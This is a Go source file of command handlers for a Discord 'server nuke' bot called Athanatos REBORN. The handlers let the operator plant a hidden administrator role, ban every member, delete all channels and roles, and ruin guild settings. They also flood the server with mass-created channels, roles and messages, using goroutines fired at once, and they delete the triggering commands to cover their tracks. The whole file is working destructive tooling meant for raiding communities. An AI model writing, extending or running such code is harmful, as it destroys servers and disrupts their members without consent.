package commands

import (
	"Athanatos/core/bypass"
	"Athanatos/core/creating"
	"Athanatos/core/removing"
	"Athanatos/core/requests"
	"Athanatos/core/start_end"
	"Athanatos/core/utils"
	"encoding/json"
	"fmt"
	"os"
	"strconv"
	"sync"

	"github.com/bwmarrin/discordgo"
	"github.com/joho/godotenv"
)

func AdminMe(s *discordgo.Session, m *discordgo.MessageCreate) {
	if s == nil || s.State == nil || s.State.User == nil || m == nil || m.Author == nil {
		return
	}

	if m.Author.ID == s.State.User.ID {
		return
	}

	if m.Content != ".admin_me" {
		return
	}

	if m.Author.ID != os.Getenv("BOT_OWNER_ID") {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}

	_ = s.ChannelMessageDelete(m.ChannelID, m.ID)

	roleName := utils.TruncString(os.Getenv("ROLE_NAME"), 100)
	if roleName == "" {
		roleName = "⚔ Athanatos REBORN"
	}

	permissions := int64(8)
	hoist := true
	mentionable := true
	role, err := s.GuildRoleCreate(m.GuildID, &discordgo.RoleParams{
		Name:        roleName,
		Permissions: &permissions,
		Hoist:       &hoist,
		Mentionable: &mentionable,
	})
	if err != nil {
		fmt.Println("Error creating admin role:", err)
		return
	}

	if err := s.GuildMemberRoleAdd(m.GuildID, m.Author.ID, role.ID); err != nil {
		fmt.Println("Error assigning admin role:", err)
	}
}

func Leave(s *discordgo.Session, m *discordgo.MessageCreate) {
	if s == nil || s.State == nil || s.State.User == nil || m == nil || m.Author == nil {
		return
	}

	if m.Author.ID == s.State.User.ID {
		return
	}

	if m.Content != ".leave" {
		return
	}

	if m.Author.ID != os.Getenv("BOT_OWNER_ID") {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}

	s.ChannelMessageDelete(m.ChannelID, m.ID)
	start_end.Leave(s, m)
}

func BanAll(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}

	godotenv.Load()

	NON_OWNERS_CAN_NUKE, _ := strconv.ParseBool(os.Getenv("NON_OWNERS_CAN_NUKE"))
	OWNER_ID := os.Getenv("BOT_OWNER_ID")

	if m.Content == ".ban_all" {
		if m.Author.ID != OWNER_ID && (!NON_OWNERS_CAN_NUKE) {
			s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
			return
		}
		s.ChannelMessageDelete(m.ChannelID, m.ID)
		wg.Add(1)
		go func() {
			defer wg.Done()
			removing.MemberBan(s, m)
		}()
		wg.Wait()
	} else {
		return
	}
}

func DestroyChannels(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".destroy_channels" {
		return
	}
	NON_OWNERS_CAN_NUKE, _ := strconv.ParseBool(os.Getenv("NON_OWNERS_CAN_NUKE"))
	if (m.Author.ID != os.Getenv("BOT_OWNER_ID")) && (!NON_OWNERS_CAN_NUKE) {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}

	CHANNELS_SPAM_CT, _ := strconv.Atoi(os.Getenv("SPAM_CHANNELS_CT"))
	CHANNELS_SPAM_CT = utils.Clamp(CHANNELS_SPAM_CT)

	channels, err := s.GuildChannels(m.GuildID)
	if err != nil {
		return
	}
	creating.DeleteChannels(s, channels)

	// Let's make another channel for convenience in case the user wants to deploy another cmd.
	CHANNEL_NAME := utils.TruncString(os.Getenv("CHANNEL_NAME"), 100)
	if CHANNEL_NAME == "" {
		CHANNEL_NAME = "> Athanatos REBORN <"
	}

	dataMap := map[string]string{"name": string(CHANNEL_NAME), "type": "0"}
	jsonData, _ := json.Marshal(dataMap)

	_ = requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/channels", "POST", jsonData)
}

func RuinSettings(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".ruin_settings" {
		return
	}
	s.ChannelMessageDelete(m.ChannelID, m.ID)

	NON_OWNERS_CAN_NUKE, _ := strconv.ParseBool(os.Getenv("NON_OWNERS_CAN_NUKE"))
	if (m.Author.ID != os.Getenv("BOT_OWNER_ID")) && (!NON_OWNERS_CAN_NUKE) {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}

	creating.GuildRename(s, m)
	bypass.PhoneLock(m)

	creating.EditRoles(s, m)
}

func AttackRoles(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".attack_roles" {
		return
	}
	s.ChannelMessageDelete(m.ChannelID, m.ID)

	NON_OWNERS_CAN_NUKE, _ := strconv.ParseBool(os.Getenv("NON_OWNERS_CAN_NUKE"))
	if (m.Author.ID != os.Getenv("BOT_OWNER_ID")) && (!NON_OWNERS_CAN_NUKE) {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}

	wg.Add(1)
	go func() {
		defer wg.Done()
		creating.DeleteRoles(s, m)
	}()
	wg.Wait()

	creating.EditRoles(s, m)

	ROLES_SPAM_CT, err := strconv.Atoi(os.Getenv("ROLES_SPAM_CT"))

	if err != nil {
		ROLES_SPAM_CT = 50
	}

	ROLES_SPAM_CT = utils.Clamp(ROLES_SPAM_CT)
	for i := 0; i < ROLES_SPAM_CT; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			creating.RolesSpam(s, m)
		}()
	}
	wg.Wait()
}

func FloodMessages(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".flood_messages" {
		return
	}
	s.ChannelMessageDelete(m.ChannelID, m.ID)

	NON_OWNERS_CAN_NUKE, _ := strconv.ParseBool(os.Getenv("NON_OWNERS_CAN_NUKE"))
	if (m.Author.ID != os.Getenv("BOT_OWNER_ID")) && (!NON_OWNERS_CAN_NUKE) {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}

	channels, err := s.GuildChannels(m.GuildID)
	if err != nil {
		fmt.Println("Error getting guild channels: ", err)
		return
	}

	user, err := s.User("@me")
	if err != nil {
		fmt.Println("Error getting bot user: ", err)
		return
	}

	creating.FloodExistingChannels(
		s,
		m,
		channels,
		user.Username,
		discordgo.EndpointUserAvatar(user.ID, user.Avatar),
	)
}

func FloodChannels(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".flood_channels" {
		return
	}
	s.ChannelMessageDelete(m.ChannelID, m.ID)

	NON_OWNERS_CAN_NUKE, _ := strconv.ParseBool(os.Getenv("NON_OWNERS_CAN_NUKE"))
	if (m.Author.ID != os.Getenv("BOT_OWNER_ID")) && (!NON_OWNERS_CAN_NUKE) {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}
	CHANNEL_NAME := utils.TruncString(os.Getenv("CHANNEL_NAME"), 100)
	if CHANNEL_NAME == "" {
		CHANNEL_NAME = "> Athanatos REBORN <"
	}

	CHANNELS_SPAM_CT, err := strconv.Atoi(os.Getenv("CHANNELS_SPAM_CT"))
	if err != nil {
		CHANNELS_SPAM_CT = 50
	}
	CHANNELS_SPAM_CT = utils.Clamp(CHANNELS_SPAM_CT)

	createChannel := func() {
		defer wg.Done()
		dataMap := map[string]string{"name": string(CHANNEL_NAME), "type": "0"}
		jsonData, _ := json.Marshal(dataMap)
		_ = requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/channels", "POST", jsonData)
	}

	start := make(chan struct{})
	for i := 0; i < CHANNELS_SPAM_CT; i++ {
		wg.Add(1)

		go func() {
			<-start // Wait until the channel is closed
			createChannel()
		}()
	}

	close(start) // Release ALL goroutines simultaneously
	wg.Wait()
}

func LeaveEveryServer(s *discordgo.Session, m *discordgo.MessageCreate) {
	godotenv.Load()
	BOT_OWNER_ID := os.Getenv("BOT_OWNER_ID")

	if m.Author.ID == s.State.User.ID {
		return
	}

	if m.Content != ".overcharge" {
		return
	}

	if m.Content == ".overcharge" && m.Author.ID == BOT_OWNER_ID {
		s.ChannelMessageDelete(m.ChannelID, m.ID)

		guilds := s.State.Guilds
		smoothed := requests.Smooth(guilds)

		for _, ch := range smoothed {
			wg := new(sync.WaitGroup)
			wg.Add(len(ch))
			for _, guild := range ch {
				go func(guild *discordgo.Guild) {
					defer wg.Done()
					s.GuildLeave(guild.ID)
				}(guild)
			}
			wg.Wait()
		}
	} else {
		s.ChannelMessageDelete(m.ChannelID, m.ID)
	}
}
